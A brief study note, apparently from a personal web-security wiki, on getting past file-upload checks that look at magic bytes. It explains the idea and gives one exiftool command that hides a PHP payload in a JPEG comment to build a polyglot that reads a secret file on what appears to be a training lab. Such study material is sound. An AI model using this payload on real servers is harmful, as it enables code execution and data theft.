---
tags:
  - web
  - file-upload
  - exiftool
  - rce
---
# File Upload - Magic Bytes & Polyglots (`exiftool`)

Some servers verify file contents by checking leading **magic bytes** instead of relying only on the extension or `Content-Type` header (for example, JPEG files start with `FF D8 FF`).

## Creating a PHP/JPEG Polyglot with `exiftool`
Embed a PHP payload inside the metadata comment of a valid JPEG image so it passes image validation while still executing as PHP when requested:
```bash
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" shell.jpg -o polyglot.php
```
- `shell.jpg` — Valid source JPEG providing the legitimate magic bytes.
- `-Comment="..."` — Injects the PHP payload into the image metadata.
- `-o polyglot.php` — Saves the combined polyglot file with a `.php` extension.

## Related
- [[File Upload - Static Handling & Content-Type Bypass]]
- [[File Upload - Path Traversal & Blacklist Bypasses (.htaccess, web.config)]]